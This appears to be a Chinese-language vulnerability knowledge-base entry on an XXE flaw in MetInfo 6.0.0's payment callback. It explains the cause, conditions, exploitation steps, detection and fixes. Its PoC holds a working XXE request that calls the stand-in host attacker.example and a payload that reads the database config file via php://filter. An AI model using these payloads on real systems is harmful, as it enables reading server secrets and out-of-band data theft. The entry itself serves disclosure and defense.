---
id: web-generic-xxe-metinfo-600-pay-donotify-rawpost-oob
title: MetInfo 6.0.0 支付异步通知 pay.class.php 对 HTTP_RAW_POST_DATA simplexml_load_string 未禁外部实体导致 XXE（6.1.0 删除）
type: scenario
domain: web
path: web/generic/xxe
technique: metinfo-pay-donotify-simplexml-xxe
tags:
- xxe
- php
- metinfo
- cms
- simplexml
- oob
- xml
cve: []
severity: high
confidence: high
affected_versions: 6.0.0（原文；6.1.0 已删除 pay.class.php）
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:44:40+08:00'
  notes: 已对照原文核对：MetInfo 6.0.0 app/system/pay/web/pay.class.php donotify() 使用 HTTP_RAW_POST_DATA + simplexml_load_string(LIBXML_NOCDATA) 未禁外部实体，向 /member/index.php?m=web&c=pay&a=pay 提交带外部实体 XML 的盲 XXE 与日志验证均与原文截图一致；6.1.0 删除 pay.class.php 为原文明确表述；PHP 5.6 需 always_populate_raw_post_data=-1 与原文一致。
url: /docs/web/generic/xxe/web-generic-xxe-metinfo-600-pay-donotify-rawpost-oob/
draft: false
kb_aliases:
- MetInfo XXE
- 米拓 XXE
- pay.class.php XXE
- donotify simplexml_load_string
- HTTP_RAW_POST_DATA XXE
- LIBXML_NOCDATA 外部实体
---

## 一句话结论

MetInfo 6.0.0 的支付异步通知 `app/system/pay/web/pay.class.php` 中 `donotify()` 把 `$GLOBALS['HTTP_RAW_POST_DATA']` 直接交给 `simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOCDATA)`，未禁用外部实体；未登录的攻击者向支付回调接口 POST 带外部实体声明的 XML，即可让解析器读取本地文件或向攻击者/内网发起请求（盲 XXE 可用外部 DTD 带外外带）。6.1.0 已删除 `pay.class.php`。

## 原理

- **入口无需登录**：支付平台的异步通知是第三方服务器回调，`/member/index.php?m=web&c=pay&a=pay` 必须对未认证请求开放；`donotify()` 从 `$GLOBALS['HTTP_RAW_POST_DATA']` 取原始 POST 体作为 XML。该变量仅存在于 PHP < 7.0（PHP 5.6 需 `always_populate_raw_post_data` 开启；原文测试环境为 PHP 5.6.27 且 php.ini 设置 `always_populate_raw_post_data = -1`），PHP 7+ 已移除，需目标代码改用 `php://input` 才等价。
- **解析器未禁外部实体**：`simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOCDATA)` 的第三个参数只处理 CDATA，不等于禁用外部实体；只要 PHP/libxml 未调用 `libxml_disable_entity_loader(true)`（旧版本默认解析），`<!ENTITY remote SYSTEM "http://...">` 就会被加载。
- **危害路径**：外部实体 URI 支持 `file://`（读本地文件）、`http://`（SSRF/端口探测/带外）；无回显时用参数实体 + 外部 DTD 把文件内容拼进 URL 或 DNS 请求外带（Blind XXE）。
- **为什么成立**：XML 解析器在解析实体时按 URI 主动取数据，这是外部实体的设计功能；业务把原始请求体当 XML 解析且没有关闭该功能，攻击者就能让服务端替自己发起请求/读文件。

## 触发条件

- 目标为 MetInfo 6.0.0（`app/system/pay/web/pay.class.php` 存在），且支付异步通知接口可达；
- PHP 5.x 且 `HTTP_RAW_POST_DATA` 可用（PHP 7+ 已移除该变量，若代码改用 `php://input` 则不受此限）；
- PHP/libxml 允许外部实体（未调用 `libxml_disable_entity_loader(true)`，或 libxml 版本默认解析外部实体）；
- 需要回显时错误信息或业务响应可见；无回显时需有出网/内网可达的攻击者服务器做带外。

## 利用步骤

1. 审计源码搜索 `simplexml_load_string`，定位 `app/system/pay/web/pay.class.php` 的 `donotify()`，确认 XML 来源为 `$GLOBALS['HTTP_RAW_POST_DATA']` 且无过滤。
2. 向 `/member/index.php?m=web&c=pay&a=pay` 发送 `Content-Type: text/xml` 的 POST，body 为带外部实体的 XML（先测 `http://攻击者/robots.txt` 验证是否发起请求）。
3. 在攻击者服务器/DNS 日志确认收到请求；读取文件时把 URI 换成 `file:///...`（有回显/报错）或 `php://filter/convert.base64-encode/resource=...`（避免 XML 特殊字符）。
4. 盲 XXE：用参数实体引入外部 DTD，把文件内容拼进外带 URL。
5. 修复：升级到 6.1.0（删除 `pay.class.php`）或对 XML 解析显式禁用外部实体。

## PoC

```http
POST /member/index.php?m=web&c=pay&a=pay HTTP/1.1
Host: target
Content-Type: text/xml
X-Requested-With: XMLHttpRequest

<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<!DOCTYPE Quan [
<!ENTITY remote SYSTEM "http://attacker.example/robots.txt">
]>
<data>&remote;</data>
```

```xml
<!-- 读文件（有回显时） -->
<!DOCTYPE Quan [
<!ENTITY remote SYSTEM "php://filter/convert.base64-encode/resource=file:///var/www/html/config/config_db.php">
]>
<data>&remote;</data>
```

## 变体与关联

- 同类 PHP CMS 的 `simplexml_load_string` 盲 XXE：见 [[web-generic-xxe-scms-weixin-simplexml-oob]]。
- PHP libxml 显式 `LIBXML_NOENT` 的有回显读取与 php://filter 用法：见 [[web-generic-xxe-php-libxml-noent-inband-file-read]]。
- 盲 XXE 外部 DTD 带外通用链：见 [[web-generic-xxe-oob-exfil]]、[[web-generic-xxe-data-uri-upload-external-dtd-oob]]。

## 检测与防御

- 升级 MetInfo 到 6.1.0+；旧版本删除/下线 `pay.class.php` 或修复其 XML 解析。
- 所有 `simplexml_load_string`/`DOMDocument::loadXML` 前禁用外部实体（`libxml_disable_entity_loader(true)`，PHP 8 默认安全），或解析前拒绝含 `<!DOCTYPE`/`<!ENTITY` 的请求体。
- 检测：支付回调请求体出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`file://`、`php://filter`；服务端向外部/内网发起异常 HTTP/DNS 请求。
